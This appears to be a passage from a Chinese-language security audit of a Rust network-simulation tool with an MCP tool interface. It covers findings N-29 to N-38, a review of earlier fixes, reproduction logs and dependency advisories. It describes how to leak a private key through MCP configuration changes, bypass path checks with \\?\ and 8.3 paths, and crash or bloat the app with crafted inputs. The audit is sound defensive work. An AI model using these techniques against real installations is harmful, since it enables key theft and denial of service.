- **位置**：`src/core/dpapi.rs:16-24`（`protect` 失败 `None => plain.to_string()`）、`:26`（注释称「由上层校验报错」，实际全仓无此校验）、`:33-41`（`unprotect` 失败返回 `stored`）；`src/core/config.rs:49-56`（保存时旧文件复制成 `.json.bak`）
- **证据**：全仓 `grep enc:v1` 仅命中 `dpapi.rs` 自身与单测。
- **触发与影响**：① `CryptProtectData` 失败 → 团体名/口令**静默写成明文**；② 配置被拷到别的机器/用户或保护目录损坏 → `CryptUnprotectData` 失败 → 内存里 `community = "enc:v1:…"` 被当作真实口令参与比较/密钥派生，Agent 会接受「密文串当 community」的请求、界面掩码框里显示乱码、无日志无提示；用户再点保存则把密文当明文再包一层；③ 从 ≤3.8.0 升级后首次保存把旧明文文件复制为 `.bak`，明文至少多留存一轮保存周期。
- **修复建议**：`protect` 失败写 Error 日志并让保存返回警告；`unprotect` 失败返回 `Option/Result` 由上层报「口令无法解密（可能换了用户或机器），请重新填写」；保存成功后清理旧 `.bak`。

#### N-29｜中危｜Avro 解码预算仍可 ~256× 放大且误拒自产数据（H-3 修复不彻底）
- **位置**：`src/core/avro.rs:600-616`（`budget = len*8 + 65536`，每 `decode_value` 扣 1）、`:735-741`（数组计数拦截）、`:758-760`（map）
- **证据**：`null`（或全 null 字段 record）元素消耗 0 输入字节但预算只扣 1，而产物是 `serde_json::Value`（主审实测 `size_of::<Value>() = 32`）。
- **主审独立编译复现**（`%TEMP%\avrofix-check\src\bin\avro_budget2.rs`，`#[path]` 直引项目 `avro.rs`）：
  ```
  size_of::<serde_json::Value>() = 32
  payload bytes = 3, budget = 65560
  decode ERR -> 解码字段 `f6` 失败：解码元素数超出限额（数据异常或嵌套过深）
  4000 elems -> OK len=4000
  ```
  即 `array<record{15×null}>` 编码 4098 条只有 3 字节 payload（自编码数据合法），解码却报预算超限（**误拒**）。放大面：`array<null>` 用块头凑出 1 MB 输入即可把预算抬到 8,065,560 → 最坏解出约 8.06M 个 `Value` ≈ **246 MiB**（32 MB 消息理论上更大）；32 MB 的 Kafka 订阅缓冲放开后足以触发 OOM abort（`panic="unwind"` 兜不住）。
- **修复建议**：对「零消耗元素类型」设硬元素上限（如 ≤ 1e5）或按输出字节（32 B/元素）设总内存上限；补 `encode → decode` 往返单测覆盖「全 null 字段 record 数组」。

#### N-30｜中危｜`FieldMode::Time` 非法格式串使 chrono `to_string()` panic → 采样 tick 持续 panic / 发送任务中断
- **位置**：`src/core/fields.rs:153-160`（`chrono::Local::now().format(fmt).to_string()`）；影响面 `src/main.rs:552`（`sample()` 内 `make_preview`）、`main.rs:482-496`（`catch_unwind` 吞掉后 `continue`）
- **证据**：chrono 0.4.46 对非法格式返回 `fmt::Error`，`DelayedFormat` 的 `Display` 把它交回 `to_string()`，后者对 Display 返回 Err **panic**（`alloc\src\string.rs:2992: a Display implementation returned an error unexpectedly: Error`）。
- **主审独立编译复现**（`%TEMP%\avrofix-check\src\bin\chrono_fmt.rs`）：
  ```
  fmt="%Y-%m-%d %H:%M:%S%" -> PANIC
  fmt="%.2f" -> PANIC
  fmt="%Y-%m-%d %H:%M:%S" -> OK "2026-12-25 23:32:11"
  fmt="%q" -> OK "4"
  ```
- **触发与影响**：Syslog/Kafka 自定义字段模式选「当前时间」、格式串填 `%Y-%m-%d %H:%M:%S%` 或 `%.2f`（界面或 MCP `patch_config` 写入均可）→ 500 ms 采样 tick 每拍 panic 被 `catch_unwind` 吞掉：趋势/缓存/预览全停、界面停在旧数据、`panic.log` 因限速只留一条；正在发送时发送任务 panic 中断（日志「任务异常终止」）；格式串落盘后重启复现，只能手改 JSON 恢复。
- **修复建议**：改用 `write!(&mut String, "{}", Local::now().format(fmt))` 并在 `Err` 时回退默认格式；或在保存/校验路径用 `chrono::format::StrftimeItems` 检测 `Item::Error` 并给出中文报错。

#### N-31｜中危｜SNMP OID 条目 `min`/`max` 无长度上限 + `random_oids` 复制 → 一次 MCP 调用写出 ~64 MiB 配置并使 Agent 页每帧整份克隆
- **位置**：`src/snmp/oidgen.rs:88`（Fixed OctetString 直接 `self.min.as_bytes().to_vec()`，无截断）、`:268-276`（`default_min()` 把 `self.min.clone()` 赋给每一条生成条目）；`src/core/mcp/tools.rs:731-745`（`text()` 单字段 64 KiB）、`:1126`（`count ≤ 1000`）、`:1144-1149`（`min`/`max` 走 `text()`）；`src/mcp_host.rs:1755-1783`（写入 `agent.rand`、`generate()`、`replace` 默认 false 可累加、UI 线程同步 `config::save`）；`src/page_agent.rs:321`（`let entries = cfg.entries.clone();` 在 `take(MAX_ROWS)` 之前整份克隆）、`:443`（每行 `e.preview()`）
- **触发**：`random_oids {"count":1000,"kind":"octetstring","mode":"fixed","min":"<64 KiB 文本>"}` → 1000 条 × 64 KiB ≈ **64 MiB** 的 `entries` → `to_string_pretty` 再复制一份并写盘（`data/config/snmp_agent.json`，持久化，重启进 Agent 页照旧）；之后每帧渲染整份 `clone()` + 每行 `e.min.clone()`/`preview()` → 界面等同于卡死。变体：`import_oids`（16 MiB 文件、整体替换、无条数上限，最小条目可一次写入十几万条）、`replace=false` 反复累加；超长 OctetString 进响应 → `send_to` >65507 失败 → 每请求一行 `log_err!` 刷日志。非法 `oid` 条目会被 `parsed_oid()` 静默跳过（显示在列表里但永不响应、无提示）。
- **说明**：子代理 R1 逐条核对过 `oidgen.rs`/`ber.rs`，这些未校验条目不会导致 panic/越界/UB，属资源放大 + 校验缺失。
- **修复建议**：新增 `validate_agent_entries(&[OidEntry])`（`oid` 必须 `parse_oid_string` 成功；`min`/`max` ≤ 1024 字节；条目总数 ≤ 5000），在 `cmd_import_oids`/`cmd_upsert_oid`/`cmd_random_oids` 与界面导入/新增路径统一调用（注意 `validate_agent_cfg` 只查 bind_ip/port/version，对 entries 无效）；`oidgen.rs:88` 与 `default_min/max` 截断 ≤ 1024；`preview()` 限长 ≤ 64 B；`page_agent.rs:321` 改为只取前 `MAX_ROWS` 条（`cfg.entries.iter().take(...)`）而不是先整份 clone。**出口侧放大见 N-38**（`list_mib`/`get_config` 无上限回吐）。

### 低危

- **N-11**｜长任务阻塞其它命令（`mcp_host.rs:489-496` `if self.mcp_pending.is_some() { return; }`）：`generate_cert`（150 s）等等待期间任何 `take_command` 都不取，其它客户端提交的命令 10 s 超时后由 `bridge::submit` 删掉自己的命令文件（`bridge.rs:111-118`），永久丢失且文案误报「界面没有响应」。建议 pending 与命令取用解耦（支持并发 PendingOp），超时时区分「界面忙」。
- **N-12**｜`take_command` 解析成功后 `let _ = remove_file(&path)`（`bridge.rs:141-145`）：删除失败（杀软/索引器持句柄）→ 下一拍再次取到同一命令反复执行（追加型命令最明显）。建议删除失败改 `rename` 成 `.done` 后再返回，或维护已执行 id 短表。
- **N-13**｜工具元数据（`mcp/tools.rs:319,381,393` `snmp_query`/`probe_tls`/`probe_ssh` 用 `wr` 但可写 `exportPath`；`:486 generate_kem` 用 `wr` 但先 `remove_dir_all` 同名目录；`:600 upsert_oid` 用 `wr` 但无 `index` 时追加非幂等）。建议前三个与 `generate_kem` 改 `wrd`，`upsert_oid` 标 `idempotent=false`。
- **N-14**｜`patch_config` 未知字段静默丢弃（`mcp_host.rs:135-151,931-934,1252`；各配置结构无 `deny_unknown_fields`）。主审实机：`patch_config {"section":"syslog","patch":{"eps_typo":123}}` → `isError=False, message='syslog 配置已更新并保存（eps_typo）', keys=['eps_typo']`，而 `syslog.json` 字节未变、`eps_typo` 未落盘。建议 patch 顶层键与目标结构已知键求差，未知键报错。
- **N-15**｜界面已选外部 `log_file` 后，任何 syslog/kafka 补丁都被拒（`mcp_host.rs:942-954,1017-1029` 校验的是 merge 后的完整配置）。建议仅在 patch 触及 `body_source`/`log_file` 时校验，值未变的既有路径放行。
- **N-16**｜单实例第二进程日志不落盘（`main.rs:1324-1340` 的 `bus().push` 早于 `attach_file()`；`attach_file` 只在 `App::new` 里调用 `main.rs:344`，而 `acquire()` 在 `main.rs:1408` 启动界面之前执行，随后直接 `return`）。建议 `main()` 在 `acquire()` 前 `attach_file()` 或在 acquire 内直接追加写 runtime.log。
- **N-17**｜`decode_oid` 子标识 `acc as u32`（`snmp/ber.rs:443-473`）与 `decode_uint(..) as u32`（`:487-489`）：`…99999.4294967296` 被截断为 `…99999.0`，Counter32/Gauge32/TimeTicks >u32::MAX 截断为 0。建议超界 `bail!`。
- **N-18**｜历史 `mcp_access.jsonl` 明文口令不重脱敏（`core/settings.rs:254-283` `recent_accesses` 原样返回 `args`/`detail`，`pages.rs:85,343` 直接渲染；3.9.0 只在写入时脱敏）。升级前写入的 `"p12Password":"…"` 等仍显示在界面「AI 访问日志」。建议读出口统一 `redact_text`（并把 `"key":"value"` 形态纳入键名匹配）并归档旧文件。
- **N-19**｜SNMP Agent 空团体名（`snmp/agent.rs:75` 默认 `""`，`:211-220` 比较 `msg.community != cfg.community.as_bytes()`，空==空成立；`validate_agent_cfg` 不拦）：实为「任意空 community 请求均应答」；启动日志只写「不回显」无未设提示。建议 `version != 3` 时要求 community 非空，或日志明确警示。
- **N-20**｜证书临时目录清理非 RAII（`certs/gen.rs:478-487` 仅 `if res.is_err()` 清理；`state.rs:1801-1806` 的 `catch_unwind` 把 panic 转为 Err 时目录已无人清理；强杀/断电同理）。建议用 `core::task::DropGuard` RAII，成功路径 disarm。
- **N-21**｜`ensure_engines_async` 线程无失败保护（`state.rs:1178-1188`：`std::thread::spawn` 失败会在 `page_certs.rs:72` 的 render 路径 panic；线程体 panic 时 `detecting` 永为 true、引擎列表永久为空，每次 MCP 命令还多卡 6 秒忙等）。建议 `Builder::spawn` 处理 Err + `catch_unwind` + `DropGuard` 复位。
- **N-22**｜`import_oids` 仍不限目录（`mcp_host.rs:1812-1834` 仅 `.json`+16 MiB）；`if let Ok(meta) = metadata(p)` 失败时跳过大小检查，随后 `read_to_string` 无上限；导入的 `Vec<OidEntry>` 未校验即保存（见 N-31）。建议统一白名单目录、`File::open()?.take(16 MiB+1)`、导入后校验。
- **N-32**｜SNMP Trap / 查询校验用 `check_host` 放行域名（`state.rs:1317,306`），运行时 `format!("{}:{}", …).parse::<SocketAddr>()` 只吃 IP 字面量（`snmp/trap.rs:97,102`、`snmp/client.rs:499-501`）→ 校验通过但必然失败（Trap 任务线程报 `invalid socket address syntax`，界面已显示「开始发送 Trap → host:162」）。建议运行时改用 `tokio::net::lookup_host`（与 syslog 一致）或校验改 `check_ip`。
- **N-33**｜`run_udp` 全程不调用 `frame()`（`syslog/sender.rs:97-203`），`pad_to`/`framing` 在默认 UDP 下完全无效（`syslog/mod.rs:98-99` 注释与 `page_syslog.rs:532` 文案却称「补齐字节数」）；且 `check_pad_to` 上限 65507 是帧前长度：Newline 帧实为 65508 B、OctetCounting 为 65513 B（IPv4 UDP 单包上限 65507 → 必 `WSAEMSGSIZE`）；上限也把旧 TCP 下合法的大 `pad_to` 配置直接拒（与 `frame()` 的 `.min(65_507)` 静默截断口径不一致）。建议 UDP 也走 `frame()`、上限按 framing 折算、按 transport 分档校验。
- **N-34**｜`patch_config` 的 `kafka_consume` 段无任何段级校验（`mcp_host.rs:1043-1063` 直接 `save`；`state.rs:1359-1368` 的 `validate_consume` 只查 brokers/topic 且只接在界面启动路径），`max_bytes` 无上界（`kafka/consumer.rs:312` `1..cfg.max_bytes.max(1024)`）→ MCP 可设 2 GB，fetch 缓冲可达 GB 级。建议补 `validate_consume_cfg`（`max_bytes` ∈ [1024, 16 MiB]、`partition` 限幅）并由 MCP 共用。
- **N-35**｜`validate_kafka_cfg` 拒绝 `batch_size == 0`（`state.rs:1334-1339`），而 3.8.0 旧配置与 `kafka/producer.rs:245-247` 的 `.max(1)` 兜底允许 0 → 升级后点「开始生产」报「批大小必须 ≥ 1」无法启动（同型 `eps=0` 也被 `check_eps` 拒）。建议加载/校验时把 0 归一化为默认值而非硬拒。
- **N-36**｜`((cfg.total_limit - current) as u32).min(batch)`（`kafka/producer.rs:244-248`、`syslog/sender.rs:144-148,314-318`）先截 `u32` 再取 min：`total_limit` 为 2^32 倍数时 `want=0` → `TokenBucket::take(0)` 因 `max(1)` 返回 1 → 批量退化为逐条发送（吞吐掉到 eps 上限附近，无报错）。建议 `((limit - current).min(batch as u64)).max(1) as u32`。
- **N-38**｜只读工具输出无上限：`list_mib` 的 schema 为 `json!({})`、无 `limit` 参数（对照 `list_logs:229`/`list_certs:245`/`list_samples:261` 都有 `limit_prop`；`tools.rs:266-270`），`answers::mib()`（`answers.rs:432-453`）把 `cfg.entries` 全量映射为 JSON；`get_config`（`tools.rs:832-836`、`answers.rs:351-375`）在 `section=snmp_agent` 时同样全量回吐含 `entries` 的整段配置；输出侧 `core/mcp/mod.rs:116-119` 直接 `to_writer` 一整行、无长度检查（4 MiB `MAX_LINE` 只约束输入），且 `:269` 的 `answer.to_string()` 与 `:236-239` 为取 `detail` 的再次 `to_string()` 使峰值约 3 份。与 N-31 叠加：先用 `random_oids`/`import_oids` 撑大配置，再调一次 `list_mib` → `--mcp` 进程拼出几十至上百 MiB 单行响应（读工具无需界面窗口即可触发）。建议：`list_mib` 加 `limit`（默认 200 / 上限 2000）与 `offset`、`min`/`max` 预览截断 ≤ 64 B；`get_config` 的 `snmp_agent` 段将 `entries` 摘要化（或 `includeEntries=false` 默认不返回）；`mod.rs` 出口加输出上限（如 1 MiB，超出返回 `isError` 提示用 `limit`），并在截断后的文本上再取 `detail`。

### 提示

- **N-23**｜PKCS#12 口令含 `\n`/`\r` 经 `-passout stdin` 时 openssl 只读第一行，产物口令与回报不一致；全空白口令只给 warning 跳过导出（`core/proc.rs:60-69`、`certs/gen.rs:663-694`、`mcp_host.rs:1355-1357`）。建议拒绝含换行/空白的 p12 口令并明确报错。
- **N-24**｜`record_access` 的 `tool` 字段未单行化/限长（`core/mcp/mod.rs:286-298`，未知工具名也记一条）→ 4 MiB 请求可把超长 name 写进 `mcp_access.jsonl` 并展示在 UI。建议 `truncate_chars(&single_line(tool), 64)`。
- **N-25**｜TLCP `Permissive distid` 回退静默（`syslog/tlsutil.rs:229-232` `audit_on_fallback: None`）且服务端叶子证书无条件入锚点（`:280-282`），与注释「两种信任方式二选一」不符（安全性由公钥固定兜住，不构成漏洞）。
- **N-26**｜`clean_log_line` 未清洗 U+0085/U+2028/U+2029 等 Unicode 行分隔符（`core/logbus.rs:129-148`）。
- **N-27**｜SNMP community / USM MAC 比较非常量时间（`snmp/agent.rs:211,482`、`snmp/client.rs:343`）——UDP 场景下实际风险极低，属规范项。
- **N-28**｜changelog 3.9.0 声称「tokio worker 按核数」，`main.rs:182-186` 仍是 `.worker_threads(2)`，全仓无 `available_parallelism`（旧项 L-21 未落地）；且 3.9.0 每个受看护任务多派 1 个监督任务，2 个 worker 的负载比 3.8 更重。
- **N-37**｜`csv_escape` 对 `-` 前缀无差别加 `'`（`core/util.rs:176-189`）：SNMP 负整数、Zeek 的 `-` 占位符导出成带撇号文本（`'-5`），Excel 里丢数值语义（`\t`/`\r` 开头已由 `is_control()` 处理，安全）。建议 `-` 只在后随非数字时才中和，或纯数值不加 `'`。

---

## 2. 上一轮 43 项复核（R5 独立复核 + R2/R5 交叉补正 + 主审抽检）

> 统计：**已修复 35 / 部分修复 7 / 未修复 1 = 43**。R5 在两轮交叉复核后补正了 H-7 的绕过面（N-4）与 H-6 的纵深防御弱化（N-5），H-6 仍记「已修复（主链已断，`%TEMP%` 子项 best-effort）」。

| 编号 | 级别 | 原问题 | 状态 | 当前证据 |
|---|---|---|---|---|
| H-1 | 高 | pad_to / batch_size 无上限 | 已修复 | `validate.rs:97-103`、`main.rs:162`、`sender.rs:44`、`state.rs:1337`（界面/MCP/重启四入口全覆盖） |
| H-2 | 高 | 后台任务 panic 不复位 | 已修复 | `core/task.rs:30-68`；接入 `syslog/mod.rs:195`、`kafka/mod.rs:297`、`snmp/agent.rs:106`、`snmp/trap.rs:84`、`kafka/consumer.rs:176`、`state.rs:1725`、`page_probe.rs:759` |
| H-3 | 高 | Avro 无界分配 | **部分修复 → N-29** | `core/avro.rs:596-616,666,736-738,758-760` 加了预算，但零消耗元素仍可 256× 放大且误拒自产数据 |
| H-4 | 高 | P12 口令进 argv/回显 | 已修复 | `certs/gen.rs:677-685,324-346,374-386`、`core/proc.rs:60-72` |
| H-5 | 高 | SNMP 团体名明文入日志 | 已修复 | `snmp/agent.rs:148-155,212-218`、`state.rs:1397-1400`、`core/logbus.rs:64-87,129-148`、`answers.rs:241-245` |
| H-6 | 高 | MCP 可执行任意 exe | 已修复（主链已断，**纵深防御弱 → N-5**） | 6 入口均经 `probe_user`（`state.rs:1055/1093/1126`、`mcp_host.rs:777/1368/1179`）；UNC/相对名/任意文件名/非文件四道门有效；但 stem 放行 `.bat`、无目录白名单、`%TEMP%` 守卫可被 `\\?\` 绕过 |
| H-7 | 高 | MCP 导出可写任意路径 | **部分修复 → N-4** | 5 入口过 `safe_export_path`（`mcp_host.rs:836,1455,1571,1626,1856`）+ 审计；扩展名白名单/`..` 拦截有效；但禁写目录判定可被 `\\?\`/`\\.\`/尾随点/8.3 绕过；目录白名单、已存在拒绝覆盖、`export_cert` 的 `.key/.p12` 不过扩展名白名单（`:1640-1647`）三项未做 |
| H-8 | 高 | MCP 任意 log_file 外发 | **部分修复 → N-1** | `mcp_host.rs:90-114,948-954,1023-1029` 仅判 `data_root` 之内，含 `certs/keys` → 私钥外发（主审实机复现） |
| M-1 | 中 | TLS 不校验无提示 | 已修复 | `page_syslog.rs:347-356`、`main.rs:166-175,679` |
| M-2 | 中 | 命令桥非原子/误删 | 已修复 | `core/mcp/bridge.rs:66-161` |
| M-3 | 中 | 参数明文落盘 | 已修复 | `bridge.rs:46-64,143,170-198`、`main.rs:1363` |
| M-4 | 中 | 临时私钥不清理 | 已修复 | `certs/gen.rs:478-487,465-470,813-841`、`main.rs:1362`（残：panic 路径→N-20） |
| M-5 | 中 | 子进程无超时/渲染阻塞 | 已修复 | `core/proc.rs:34-119`、`engine.rs:37/43`、`gen.rs:320`、`state.rs:1177-1188`、`page_certs.rs:72`（残：其它 UI 线程入口→N-7、join→N-6） |
| M-6 | 中 | 单实例按标题匹配 | 已修复 | `main.rs:1206-1274,1320-1340`（残：日志落盘→N-16） |
| M-7 | 中 | Kafka 缓冲按条数 | 已修复 | `kafka/consumer.rs:8,108-112,428-434`、`page_kafka.rs:919` |
| M-8 | 中 | GETBULK 放大 | 已修复 | `snmp/agent.rs:23,347-376` |
| M-9 | 中 | SNMP 口令明文/弱口令/空口令 | 已修复 | `core/dpapi.rs` + `snmp/agent.rs:31/35/56/74-79`、`client.rs:44/47/70`、`trap.rs:29`、`usm.rs:137-149`（副作用回归→N-3；fail-open→N-10） |
| M-10 | 中 | 异步结果错配/超时口径 | 已修复 | `mcp_host.rs:19-29,359-364,1270-1271,1580-1585`、`tools.rs:781-794` |
| M-11 | 中 | patch_config 缺段级校验 | 已修复 | `mcp_host.rs:945,974,996,1020,1083`、`main.rs:737-746`（残：`kafka_consume` 段未接校验→N-34） |
| M-12 | 中 | INSTRUCTIONS 与能力矛盾 | 已修复 | `core/mcp/mod.rs:33-34` |
| M-13 | 中 | CSV 公式注入 | 已修复 | `core/util.rs:176-189`、`mcp_host.rs:409-413,878-881`、`probe/mod.rs:1394`、`pages.rs:139`、`page_snmp.rs:520`（残：GUI `note` 等三列→N-9） |
| M-14 | 中 | destructiveHint 不一致 | **部分修复 → N-13** | 12 项已改 `wrd`，`snmp_query`/`probe_tls`/`probe_ssh`/`generate_kem`/`upsert_oid` 仍 `wr` |
| L-1 | 低 | sm_supported 切片 panic | 已修复 | `certs/engine.rs:250-257` |
| L-2 | 低 | {{pri}} 溢出 | 已修复 | `core/template.rs:169-172` |
| L-3 | 低 | v3 负数解码 | 已修复 | `snmp/v3.rs:155-165` |
| L-4 | 低 | BER 9 字节整数 | 已修复 | `snmp/ber.rs:427-441` |
| L-5 | 低 | Avro checked_neg/$len | 已修复 | `core/avro.rs:729-734,752-757,545-550` |
| L-6 | 低 | probe SNI/握手缓冲 | 已修复 | `probe/mod.rs:1049-1057`、`probe/tls.rs:405,258,269,325-330` |
| L-7 | 低 | MCP stdio 行长度/文本参数 | 已修复 | `core/mcp/mod.rs:61-111`、`tools.rs:728-745,1097-1101` |
| L-8 | 低 | Mutex unwrap 中毒 | **部分修复** | 34 处已改；**残留 1 处**：`core/stats.rs:70-75` `self.started.lock().unwrap()`（跨行写法，`snapshot()` 由 UI 每 500 ms 调用） |
| L-9 | 低 | HighResTimer 死代码 | 已修复 | `main.rs:1412`（`timer.rs:1` 残留 `#![allow(dead_code)]`） |
| L-10 | 低 | panic.log 无轮转 | 已修复 | `main.rs:1120-1152` |
| L-11 | 低 | v1 noSuchName | 已修复 | `snmp/agent.rs:280-293` |
| L-12 | 低 | oidgen counter64 | 已修复 | `snmp/oidgen.rs:106-110` |
| L-13 | 低 | import_oids 任意路径 | **部分修复 → N-22 / N-31** | `mcp_host.rs:1814-1826` 仅加 `.json`+16 MiB，无目录限制、无条数/字段上限 |
| L-14 | 低 | data_root 探测写文件 | 已修复 | `core/util.rs:123-162` |
| L-15 | 低 | detail 不脱敏 | 已修复 | `core/mcp/mod.rs:294` |
| L-16 | 低 | 两套脱敏规则 | 已修复 | `core/mcp/mod.rs:332-348`、`answers.rs:325-348`（守卫单测仍缺 `config_section` 用例） |
| L-17 | 低 | decode_oid 回绕 | 已修复 | `snmp/ber.rs:450-456`（残：u32 截断→N-17） |
| L-18 | 提示 | 依赖公告 | **部分修复** | `rustls-pemfile` 已移除（`Cargo.lock` 0 命中）；`rsa 0.9.10`、`crypto-bigint 0.5.5` 仍在（见第 4 节） |
| L-19 | 提示 | ai_access 默认开启 | **部分修复（既定行为）** | `core/settings.rs:20-21,39-48`、`main.rs:377-383` 增可关闭开关与日志；默认仍开 |
| L-20 | 提示 | get_config 返回绝对路径 | 已修复 | `answers.rs:5` 注释已对齐现实 |
| L-21 | 提示 | tokio 2 worker | **未修复 → N-28** | `main.rs:182-186` 仍 `worker_threads(2)` |

---

## 3. 主审实机 / 独立编译复现记录

| 复现 | 工具/脚本 | 结果 | 清理 |
|---|---|---|---|
| N-1 私钥外发 | `%TEMP%\poc_h8_key_exfil.py`（隔离目录真实 exe + MCP） | `generate_cert` → `patch_config log_file=data\certs\auditkey.key` → `start_syslog` → 53 个 UDP 包含 `-----BEGIN PRIVATE KEY-----` | 已 `delete_cert`、还原 syslog 为 Builtin |
| N-4 禁写目录绕过 | `%TEMP%\mcp_probe_bypass.py` | `\\?\`、`//?/`、绝对路径 `config.` 三种写法 `export_oids` 写入 `data\config` 成功；`\\?\` 下 `export_logs` 写入 `data\certs` 成功；正常路径仍被拒 | 已删除全部 `probe_*.json/csv` |
| N-5 `.bat` 引擎 | 内联脚本（MCP `set_cert_engine`） | `%TEMP%\fakeeng\openssl.bat` 返回成功并持久化 `engine_path` | 已还原 `certs.json`、删除 `fakeeng` |
| N-14 未知字段 | 内联脚本（MCP `patch_config`） | `{"eps_typo":123}` 回报成功但 `syslog.json` 未变 | 无需清理（未写入） |
| N-29 Avro 预算 | `%TEMP%\avrofix-check\src\bin\avro_budget2.rs`（`#[path]` 直引项目 `avro.rs`） | `size_of::<Value>()=32`；`array<record{15×null}>` 4098 条（payload 3 B）→ ERR；4000 条 → OK | 只读，无副作用 |
| N-30 chrono 格式 | `%TEMP%\avrofix-check\src\bin\chrono_fmt.rs`（chrono 0.4.46） | `"%Y-%m-%d %H:%M:%S%"`、`"%.2f"` → PANIC；合法格式 OK | 只读 |
| N-4 补充（8.3/`\\.\`） | R2/R5 的 Win32 层 python 复刻（`GetShortPathNameW` 实测本卷 8.3 已开） | `path_within` 判定 False，写入成功 | 子代理已清理 |

> 复现前后核对：`data\config` 无残留 `probe_*`/`auditkey`；无 datasim 残留进程；`certs.json` 的 `engine_path` 已还原为空串；`src/`、交付归档未改动。

---

## 4. 构建、静态检查与依赖公告

- **clippy（1.100.1，项目当前工具链，2026-12-25）**：`cargo clippy --release --offline --target x86_64-pc-windows-gnu` → EXIT 0，**37 条**（均为风格/性能，无 correctness）。
- **OSV 查询**（`%TEMP%\osv_scan.py` 批量查 `Cargo.lock` 888 个 registry 包）：命中 **8 个包 / 9 条公告**：

| 包 | 版本 | 公告 | 是否在 Windows 目标构建图（`cargo tree --target x86_64-pc-windows-gnu -i`） |
|---|---|---|---|
| rsa | 0.9.10 | RUSTSEC-2023-0071 / GHSA-c38w-74pg-36hr（Marvin Attack，中危） | 在：`gm-tlcp 0.8.1`（vendor）→ rsa；当前代码未走 RSA 解密 |
| crypto-bigint | 0.5.5 | RUSTSEC-2026-0387（定时侧信道） | 在：`elliptic-curve 0.13.8` ← `gm-crypto` / `gm-tlcp` / `sm2` |
| chrono | 0.4.46 | RUSTSEC-2026-0543（unmaintained） | 在：直接依赖 + `rskafka` |
| ttf-parser | 0.25.1 | RUSTSEC-2026-0192（unmaintained） | 在：直接依赖 + `gpui`（界面字体解析） |
| paste | 1.0.15 | RUSTSEC-2024-0436（unmaintained） | 在：`gpui-component`（proc-macro，仅编译期） |
| zbus_names / zvariant / zvariant_derive | 4.3.5 / 5.15.1 / 5.15.1 | RUSTSEC-2026-0371/0370/0372（unmaintained） | **不在** Windows 目标图（`cargo tree` nothing to print） |

  `rustls-pemfile` 已从 `Cargo.toml` 与 `Cargo.lock` 消失（L-18 部分完成）；`rsa`/`crypto-bigint` 仍为 `gm-tlcp` / `gm-crypto` 的传递依赖，`src/` 与 `docs/` 中仍无这两条公告的留痕（建议在 `Cargo.toml` 旁注明「已知公告 + 升级阻塞点」）。

---

## 5. 正面确认（抽检汇总）

- **unsafe/FFI**：全仓仅 8 处 `unsafe` 块（`dpapi.rs` 2、`timer.rs` 2、`main.rs` 4）+ 1 个 `unsafe extern "system" fn`；`DataBlob` 布局、`CryptProtectData/UnprotectData` 签名、`LocalFree` 释放、`CRYPTPROTECT_UI_FORBIDDEN`、失败分支无 UB；`CreateMutexW/GetLastError` 顺序、`EnumWindows` 回调 `lparam` 生命周期、`OpenProcess/QueryFullProcessImageNameW/CloseHandle` 均正确；无 `static mut`/`transmute`/`mem::forget`/`Box::leak`。
- **任务看护与锁**：`spawn_guarded`/`spawn_supervised` 所有调用点都在 `tokiort().enter()` 上下文中（`main.rs:682/774`、`state.rs:1392/1455/1544/1607/1723`、`page_probe.rs:757`）；无锁跨 `.await`；`panic.log` 限速/轮转无重入；`cleanup_stale_tmp`（1h）与 `bridge::cleanup_stale`（600s）不会误删在用/等待中文件。
- **MCP 机制**：桥命令 id 由 `Uuid::new_v4()` 生成（客户端不可控，无路径穿越）；`write_atomic` 临时文件不被 `take_command` 误读；stdio 4 MiB 上限在 `fill_buf/consume` 阶段生效无 O(n²)；所有文本入参 64 KiB、patch 256 KiB；`NAMES` 37 工具与 `list/call` 一一对应；`ai_access` 关闭时 37 工具统一拦截；`summarize_args`/`detail`/`mask_secrets` 共用一套敏感键，`record_access` 先脱敏后截断。
- **密码学/TLS**：`-subj` 拒绝 `/` 与换行，无参数注入；`redact_args` 覆盖 `-passout/-passin` 下一项与 `pass:` 值；USM `password_to_key`/`localize_key`/AES IV/salt/mac_len 符合 RFC 3414/7860；`verify_server=true` 不静默降级；probe 握手状态机 `hs_off` 游标无越界与退化；`clean_log_line` 按字符截断安全；`as_int`/`{{pri}}`/`oidgen` counter64 修复行为正确。
- **解析器/状态**：Avro 递归深度受 `serde_json` 默认 128 层限制（schema 不支持具名引用，无法自引用 → 不会栈溢出）；`read_len` 负值拒绝；Kafka 缓冲记账与淘汰无下溢/死循环；`cleanup_stale_tmp` 不碰其它目录；`{{pri}}` 限幅不影响正常 facility；`data_root/logs_dir` OnceLock 单目录语义正确；`path_within` 对 `C:\Temp` vs `C:\Temp2` 不会误匹配；探测报告 CSV 仅 `&'static str` 未转义（无法注入）；`Template` 解析与 `rewrite_line` 字符边界安全。

---

## 6. 修复优先级建议

| 优先级 | 项 | 说明 |
|---|---|---|
| **P0（发 3.9.1 前必修）** | N-1（私钥外发）、N-2（SNMPv3 auth 绕过）、N-3（v3 不加密回归）、N-4（导出路径绕过）、N-5（引擎 `.bat`/目录白名单）、N-29（Avro 预算）、N-30（Time 格式 panic）、N-31（OID 条目放大） | 3 项主审实机复现、2 项独立编译复现、1 项功能不可用 |
| **P1** | N-6、N-7、N-8、N-9、N-10；N-13（M-14 残余）；L-8 残留 1 处（`stats.rs:72`）；N-28/changelog 更正 | 健壮性/正确性/文档一致性 |
| **P2** | N-11、N-12、N-14～N-22、N-32～N-38；L-18 留痕；`kafka_consume` 段校验（并入 N-34） | 体验与加固 |

---

## 7. 方法学与覆盖

- **并行子代理**：R1（unsafe/FFI/进程/并发 + 追加 R1-9 资源放大）、R2（MCP 边界/路径/命令桥/元数据，含两轮补正）、R3（密码学/TLS/脱敏/SNMP/日志）、R4（解析器健壮性/状态校验/回归/状态校验与 UI 数据路径）、R5（43 项旧项逐项复核：入口穷举 + 跨行正则 + 反向绕过验证，含两轮补正）。子代理间就 H-6/H-7/H-8 的绕过面互相回执（R2↔R5↔R1），主审对冲突口径取并集并抽查。
- **主审**：调度与仲裁；对子代理关键结论逐条读码复核（N-1/N-2/N-3/N-4/N-5/N-7/N-9/N-14/N-28/N-31 等）；7 组复现；clippy；OSV 888 包批量查询 + `cargo tree` 核对在 Windows 目标图中的归属；检查项目与交付物未被修改、探针清理干净。
